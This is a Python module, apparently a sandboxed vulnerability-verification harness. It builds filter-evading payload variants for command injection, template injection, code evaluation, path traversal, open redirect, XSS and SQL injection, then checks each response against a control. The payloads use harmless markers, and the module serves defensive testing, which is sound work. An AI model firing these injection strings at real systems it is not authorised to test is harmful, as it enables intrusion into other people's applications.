"""Several forms of one attack for each class, each with its control, for an application that runs in our own sandbox.

A patch is no fix when it stops the one payload that was reported. So each class has forms that share no sign a filter could
look for. A form holds when the answer shows a computed value, a planted file, or an answer that follows a condition, and the
control beside it does not. Nothing here reads, changes or stops anything: the values print, compare and point.
"""
from __future__ import annotations

import html
import json
import re
import secrets
from collections.abc import Awaitable, Callable
from dataclasses import dataclass, field, replace
from urllib.parse import parse_qsl, quote, quote_plus, urlencode, urljoin, urlsplit

NOWHERE = "elsewhere.invalid"


@dataclass(frozen=True)
class Request:
    """The request of the finding, and which of its inputs is the one."""
    method: str
    path: str                                   # with its query
    where: str = "query"                        # query | body | path | header | cookie | any
    name: str = ""
    value: str = "1"
    body: str = ""
    headers: dict[str, str] = field(default_factory=dict)

    def with_value(self, value: str) -> Request:
        if self.where == "header":
            return replace(self, headers={**self.headers, self.name: value})
        if self.where == "cookie":
            return replace(self, headers={**self.headers, "Cookie": f"{self.name}={quote(value, safe='')}"})
        path, _, query = self.path.partition("?")
        if self.where == "path":
            return replace(self, path=path.replace("{" + self.name + "}", quote(value, safe="")) + (f"?{query}" if query else ""))
        if self.where == "body" or self.where == "any" and self.method != "GET":
            return replace(self, **self._body(value))
        pairs = [(n, v) for n, v in parse_qsl(query, keep_blank_values=True) if n != self.name]
        return replace(self, path=f"{path}?{urlencode([*pairs, (self.name, value)])}")

    def _body(self, value: str) -> dict:
        try:
            fields = json.loads(self.body) if self.body.lstrip().startswith("{") else None
        except ValueError:
            fields = None
        if isinstance(fields, dict):
            return {"body": json.dumps({**fields, self.name: value}), "headers": {**self.headers, "Content-Type": "application/json"}}
        pairs = [(n, v) for n, v in parse_qsl(self.body, keep_blank_values=True) if n != self.name]
        return {"body": urlencode([*pairs, (self.name, value)]), "headers": {**self.headers, "Content-Type": "application/x-www-form-urlencoded"}}


@dataclass(frozen=True)
class Answer:
    status: int                                 # 0: none came
    headers: dict[str, str] = field(default_factory=dict)
    body: str = ""


Send = Callable[[Request], Awaitable[Answer]]


@dataclass(frozen=True)
class Marks:
    """What the sandbox and the forms share for one try: two factors, and the file that was planted beside the application."""
    a: int = field(default_factory=lambda: 1000 + secrets.randbelow(9000))
    b: int = field(default_factory=lambda: 1000 + secrets.randbelow(9000))
    word: str = field(default_factory=lambda: "m" + secrets.token_hex(6))
    file: str = ""                              # its full path in the sandbox
    content: str = field(default_factory=lambda: "planted-" + secrets.token_hex(12))

    @property
    def product(self) -> str:
        return str(self.a * self.b)


@dataclass
class Held:
    form: str
    holds: bool
    status: int


def _shell(value: str, m: Marks) -> dict[str, str]:
    said = f"echo {m.word}$(({m.a}*{m.b}))"
    return {"a second command": f"{value};{said}", "a pipe": f"{value}|{said}", "in brackets": f"{value}$({said})", "a new line": f"{value}\n{said}\n",
            "in backquotes": f"{value}`{said}`", "out of double quotes": f'{value}";{said};"',
            "out of quotes": f"{value}';{said};'"}


def _template(value: str, m: Marks) -> dict[str, str]:
    return {"double braces": f"{{{{{m.a}*{m.b}}}}}", "a statement": f"{{% if 1 %}}{{{{ {m.b} * {m.a} }}}}{{% endif %}}", "dollar braces": f"${{{m.a}*{m.b}}}",
            "percent signs": f"<%= {m.a}*{m.b} %>", "a hash": f"#{{{m.a}*{m.b}}}"}


def _code(value: str, m: Marks) -> dict[str, str]:
    return {"a sum": f"{m.a}*{m.b}", "a call": f"int({m.a}).__mul__({m.b})", "a list": f"[{m.a}*x for x in [{m.b}]]", "a script's call": f"Number({m.a})*Number({m.b})"}


def _path(value: str, m: Marks) -> dict[str, str]:
    up = "../" * 12
    return {"up and down": up + m.file.lstrip("/"), "the full path": m.file, "doubled": "....//" * 12 + m.file.lstrip("/"), "encoded twice": quote(up + m.file.lstrip("/"), safe=""),
            "from a known folder": "./" + up + m.file.lstrip("/")}


def _elsewhere(value: str, m: Marks) -> dict[str, str]:
    return {"an address": f"https://{NOWHERE}/{m.word}", "without a scheme": f"//{NOWHERE}/{m.word}", "a backslash": f"/\\{NOWHERE}/{m.word}", "a slash too many": f"///{NOWHERE}/{m.word}",
            "a login in front": f"https://localhost@{NOWHERE}/{m.word}"}


def _markup(value: str, m: Marks) -> dict[str, str]:
    return {"an image": f"<img src=x onerror={m.word}>", "a drawing": f"<svg/onload={m.word}>", "a script": f"<script>{m.word}</script>", "a detail": f"<details open ontoggle={m.word}>",
            "in capitals": f"<ScRiPt>{m.word}</sCrIpT>"}


_VALUES: dict[str, Callable[[str, Marks], dict[str, str]]] = {
    "command_injection": _shell, "ssti": _template, "code_eval": _code, "path_traversal": _path, "open_redirect": _elsewhere, "xss": _markup}
# What stands after the value, with two places for signs: the same sign makes a true condition, 9 in the second a false one.
_CONDITIONS = {"in quotes": "' AND '{0}'='{1}", "a number": " AND {0}={1}", "in double quotes": '" AND "{0}"="{1}', "without blanks": "'/**/aNd/**/'{0}'/**/lIkE/**/'{1}",
               "with or": "zz' OR '{0}'='{1}", "a number in brackets": " AND ({0})>=({1})", "to the end of the line": "' OR {0}={1} -- "}
KINDS = frozenset({*_VALUES, "sqli"})


def _proved(kind: str, sent: str, answer: Answer, m: Marks, base: str) -> bool:
    if kind == "command_injection":
        return m.word + m.product in answer.body
    if kind in ("ssti", "code_eval"):
        return m.product in answer.body
    if kind == "path_traversal":
        return m.content in answer.body
    if kind == "open_redirect":
        to = next((v for n, v in answer.headers.items() if n.lower() == "location"), "").replace("\\", "/")
        to = re.sub(r"^(https?:)?/{2,}", lambda found: (found[1] or "") + "//", to)
        return 300 <= answer.status < 400 and (urlsplit(urljoin(base, to)).hostname or "") == NOWHERE
    kind_of = next((v for n, v in answer.headers.items() if n.lower() == "content-type"), "").lower()
    return kind == "xss" and "html" in kind_of and sent in answer.body


def _without(body: str, value: str) -> str:
    """The answer without the value it repeats, in the ways a page or a header writes it."""
    for way in (value, html.escape(value), html.escape(value, quote=False), quote(value), quote(value, safe=""), quote_plus(value), json.dumps(value)[1:-1]):
        body = body.replace(way, "")
    return body


async def _follows(send: Send, asked: Request, start: str, condition: str) -> tuple[bool, int]:
    """Whether the answer follows the condition: two true ones of other signs give one answer, two false ones another."""
    values = [start + condition.format(*signs) for signs in (("7", "7"), ("7", "9"), ("5", "5"), ("5", "9"))]
    said = [await send(asked.with_value(v)) for v in values]
    shown = [(a.status, _without(a.body, v)) for a, v in zip(said, values)]
    return shown[0] == shown[2] and shown[1] == shown[3] and shown[0] != shown[1] and all(a.status for a in said), max(a.status if a.status else 599 for a in said)


async def attack(kind: str, asked: Request, send: Send, marks: Marks, base: str) -> list[Held]:
    """Every form of the class, sent once; a form counts only when the plain value does not show the same."""
    out = []
    if kind == "sqli":
        for form, condition in _CONDITIONS.items():
            holds, status = await _follows(send, asked, "" if condition.startswith("zz") else asked.value, condition)
            out.append(Held(form, holds, status))
        return out
    control = await send(asked.with_value(asked.value))
    for form, value in _VALUES[kind](asked.value, marks).items():
        answer = await send(asked.with_value(value))
        out.append(Held(form, _proved(kind, value, answer, marks, base) and not _proved(kind, value, control, marks, base), answer.status))
    return out


__all__ = ["Answer", "Held", "KINDS", "Marks", "Request", "Send", "attack"]
